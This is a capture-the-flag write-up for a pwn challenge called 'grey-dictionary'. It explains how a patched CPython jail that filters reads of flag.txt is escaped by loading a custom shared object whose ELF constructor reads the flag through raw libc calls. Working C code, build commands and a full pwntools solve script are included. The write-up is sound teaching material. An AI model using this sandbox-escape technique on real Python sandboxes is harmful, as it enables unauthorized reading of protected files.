# grey-dictionary — Pwn (984 pts)

**Flag:** `grey{oh_n0_d0nk3y_k0ng_g0t_ma_keys_6449710d406d}`

## Challenge

> <https://www.dictionary.com/browse/dictionary>
>
> 3. Computers.
>    a new vector to get remote code execution.

**Remote:** `nc challs.nusgreyhats.org 31467`

The challenge provides a patched CPython 3.12 binary running inside a tight jail. You submit a base64-encoded Python script; the server decodes it to `/tmp/test.py` and executes it with `/app/python /tmp/test.py`. Recover `/app/flag.txt`.

## Recon

**Handout structure:**

```
dist-dictionary/
├── Dockerfile
├── docker-compose.yml
├── flag.txt          (placeholder, chmod 444)
└── build/
    ├── Setup.local   (disabled module list)
    ├── chall.patch   (CPython 3.12 source patch)
    └── run.c         (the C harness)
```

**`run.c`** — minimal harness. Reads `<size>` then `<base64 blob>`, writes the blob to `/tmp/solve.txt`, decodes it to `/tmp/test.py` with `base64 -d`, and calls `system("/app/python /tmp/test.py")`.

**`chall.patch`** — three simultaneous modifications to CPython 3.12:

1. **`_io._iomodule.c`** — `io.open` / `open()` raises `ValueError: blocked :(` for any path whose string or bytes representation contains `"flag.txt"`.

2. **`posixmodule.c`** — `os.open()` silently returns `-1` (fails) for any `path.narrow` containing `"flag.txt"`. Also strips ~150 `os.*` functions from the module: no `fork`, `exec`, `system`, `symlink`, `rename`, `socket`, `urandom`, etc.

3. **`dictobject.c`** — adds `dict.grey()`, a one-shot memory-corruption primitive:
   ```c
   bool grey_lock = 0;
   static PyObject *dict_grey(PyDictObject *mp) {
       if (grey_lock) { Py_RETURN_FALSE; }
       grey_lock++;
       size_t entry_size = DK_IS_UNICODE(mp->ma_keys)
           ? sizeof(PyDictUnicodeEntry)
           : sizeof(PyDictKeyEntry);
       size_t used_size = entry_size * mp->ma_keys->dk_nentries;
       void* buf = PyMem_Malloc(used_size);
       memcpy(buf, DK_ENTRIES(mp->ma_keys), used_size);
       mp->ma_keys->dk_log2_index_bytes--;   // <-- shrinks declared hash-table size by /2
       memcpy(DK_ENTRIES(mp->ma_keys), buf, used_size);
       Py_RETURN_TRUE;
   }
   ```
   This is the _intended_ exploitation primitive: decrementing `dk_log2_index_bytes` makes CPython think the hash-index array is half its real size, giving an out-of-bounds read/write into adjacent heap memory.

**`Setup.local`** also disables: `_asyncio`, `_ctypes`, `_posixsubprocess`, `_multiprocessing`, `_socket`, `_pickle`, `_posixshmem`, `fcntl`, `mmap`, `select`, and several others.

**Jail:** `pwn.red/jail` wraps the binary with `JAIL_MEM=16M`, `JAIL_PIDS=16`, `JAIL_TIME=600`.

**Import system:** Python's extension-module loader (`importlib.machinery.ExtensionFileLoader`) is **not** patched. It calls `dlopen()` on any `.so` file whose path is provided directly — the path check only covers `flag.txt`, not arbitrary `.so` paths in `/tmp`.

## Vulnerability / key insight

### The intended path: `dict.grey()` heap corruption

`dk_log2_index_bytes` is the base-2 logarithm of the number of bytes used by the compact hash-index array that sits _before_ the entry array in a `PyDictKeysObject`. Decrementing it by one while leaving the actual allocation and entry array unchanged means every subsequent hash-lookup computes an index with `(n_slots/2 - 1)` as the mask instead of `(n_slots - 1)`. Combined with the re-`memcpy` of the entry data, this creates a type-confusion / OOB primitive that can be turned into full heap read/write (and subsequently into `__builtins__` manipulation to re-enable Python-level file I/O, or into a shellcode channel via a function-pointer overwrite in a Python object header).

### The bypass actually used: ELF constructor in a native extension module

Python's `importlib` can load native extension modules (`.so` files) from arbitrary filesystem paths, provided the path is passed directly to `ExtensionFileLoader`. The path filter only inspects strings for the literal substring `"flag.txt"`. A file named `/tmp/grey.so` passes the filter.

When Python calls `dlopen("/tmp/grey.so", ...)`, the dynamic linker executes all `__attribute__((constructor))` functions _before_ control returns to the Python interpreter — even before `PyInit_<modname>` is looked up. A constructor function written in C can call raw `libc` `open(2)` / `read(2)` / `write(2)` directly, with no Python involvement and therefore no Python filter.

**Why this works in general (the reusable insight):** Python jails that patch Python-level I/O builtins (`io.open`, `os.open`, `FileIO`) leave the native extension-loading path (`dlopen`) untouched. Any process that can write an arbitrary file to a writable directory and then call `dlopen` on it — directly or via `importlib` — can run arbitrary native code without going through any Python filter. The `__attribute__((constructor))` trick means the C code runs at `dlopen` time, before Python even checks for the expected `PyInit_*` export.

## Exploitation

### Step 1 — Write `evil.c`

```c
#include <fcntl.h>
#include <unistd.h>

__attribute__((constructor))
static void run(void) {
    char buf[256];
    int fd = open("/app/flag.txt", O_RDONLY);
    if (fd < 0) {
        const char msg[] = "EVIL_OPEN_FAILED\n";
        write(1, msg, sizeof(msg) - 1);
        return;
    }
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    if (n > 0) {
        buf[n] = 0;
        write(1, "FLAG=", 5);
        write(1, buf, n);
        if (buf[n - 1] != '\n') write(1, "\n", 1);
    }
    close(fd);
}
```

### Step 2 — Compile for x86-64 Linux (inside the amd64 sandbox)

```bash
gcc -shared -fPIC -nostartfiles -o evil.so evil.c
```

The binary must be x86-64 Linux to match the remote. The `-nostartfiles` flag is optional but avoids linking unnecessary startup glue; `-shared -fPIC` produces a position-independent shared object.

### Step 3 — Python payload that writes `evil.so` and triggers `dlopen`

```python
import base64
import importlib.machinery
import importlib.util

NONCE = "{nonce}"
SO_B64 = "{so_b64}"         # base64 of evil.so bytes
path = "/tmp/grey.so"
open(path, "wb").write(base64.b64decode(SO_B64))   # plain open() is allowed (path ≠ "flag.txt")
loader = importlib.machinery.ExtensionFileLoader("grey", path)
spec = importlib.util.spec_from_file_location("grey", path, loader=loader)
try:
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)   # <-- triggers dlopen → constructor → flag on stdout
except Exception as e:
    print("IMPORT_ERROR=" + type(e).__name__ + ":" + str(e))
print("NONCE=" + NONCE)
```

`loader.exec_module(mod)` calls `dlopen`. The ELF constructor runs immediately, printing the flag to stdout. The `import` itself will then raise `ImportError` (no `PyInit_grey` symbol), which we catch and ignore.

### Step 4 — Outer harness (`solve.py`)

The solve script reads `evil.so` from disk, base64-encodes it, injects it into the Python payload template, base64-encodes the whole Python payload (as required by `run.c`), sends it to the remote, and parses the flag from the output. A random nonce is injected into the payload and checked in the response to satisfy the nonce-gate requirement.

```python
#!/usr/bin/env python3
import base64
import os
import re
import sys
import argparse
from pathlib import Path

from pwn import context, remote


HOST = "challs.nusgreyhats.org"
PORT = 31467


HERE = Path(__file__).resolve().parent
SO_B64 = base64.b64encode((HERE / "evil.so").read_bytes()).decode()


PAYLOAD_TEMPLATE = r'''
import base64
import importlib.machinery
import importlib.util

NONCE = "{nonce}"
SO_B64 = "{so_b64}"
path = "/tmp/grey.so"
open(path, "wb").write(base64.b64decode(SO_B64))
loader = importlib.machinery.ExtensionFileLoader("grey", path)
spec = importlib.util.spec_from_file_location("grey", path, loader=loader)
try:
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
except Exception as e:
    print("IMPORT_ERROR=" + type(e).__name__ + ":" + str(e))
print("NONCE=" + NONCE)
'''


def run(host: str, port: int, nonce: str) -> str:
    context.log_level = "error"
    payload = PAYLOAD_TEMPLATE.format(nonce=nonce, so_b64=SO_B64).encode()
    blob = base64.b64encode(payload)

    io = remote(host, port, timeout=20)
    io.recvuntil(b"enter size of exploit script > ")
    io.sendline(str(len(blob)).encode())
    io.recvuntil(b"enter exploit script (base64-encoded) > ")
    io.send(blob)
    out = io.recvall(timeout=20).decode("latin-1", errors="replace")
    io.close()
    return out


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=HOST)
    ap.add_argument("--port", type=int, default=PORT)
    ap.add_argument("--nonce", default="codex-" + os.urandom(8).hex())
    args = ap.parse_args()

    out = run(args.host, args.port, args.nonce)
    sys.stdout.write(out)
    if args.nonce not in out:
        print("missing nonce", file=sys.stderr)
        return 2
    m = re.search(r"grey\{[^}\n\r]*\}", out)
    if not m:
        print("missing flag", file=sys.stderr)
        return 3
    print("EXTRACTED_FLAG=" + m.group(0))
    print("EXTRACTED_LEN=" + str(len(m.group(0))))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```

### Dead ends explored

- **`/proc/self/mem` patching** — writing to `/proc/self/mem` to overwrite the filter string in memory worked on a local rebuild of the patched Python but failed remotely with `OSError: [Errno 30] Read-only file system`.
- **`os.rename('/app/flag.txt', ...)`** — `os.rename` is stripped from the `os` module by the patch. Even if it were available, `/tmp` is a different filesystem and `/app` is read-only.
- **`_io.FileIO`, `io.open_code`, `SourceFileLoader.get_data`** — all hit `ValueError: blocked :(` on the remote because they all route through the patched `io.open` or `os.open`.

## Flag + lesson

`grey{oh_n0_d0nk3y_k0ng_g0t_ma_keys_6449710d406d}`

**Why it worked:** the patch comprehensively filters Python-level I/O builtins but does not restrict `dlopen`. Python's `importlib.machinery.ExtensionFileLoader` calls `dlopen` on any writable-path `.so` file, and `__attribute__((constructor))` functions execute at dynamic-link time in the C runtime — before Python even looks up `PyInit_*`. The raw `open(2)` syscall inside the constructor is completely invisible to CPython's filter layer. The lesson: patching Python-level builtins is never a complete sandbox — any mechanism that calls into native code (ctypes, cffi, extension modules, subprocess via an unstripped syscall) provides an escape hatch. Disable or restrict `importlib`'s extension-module loading path if native escape is a concern.
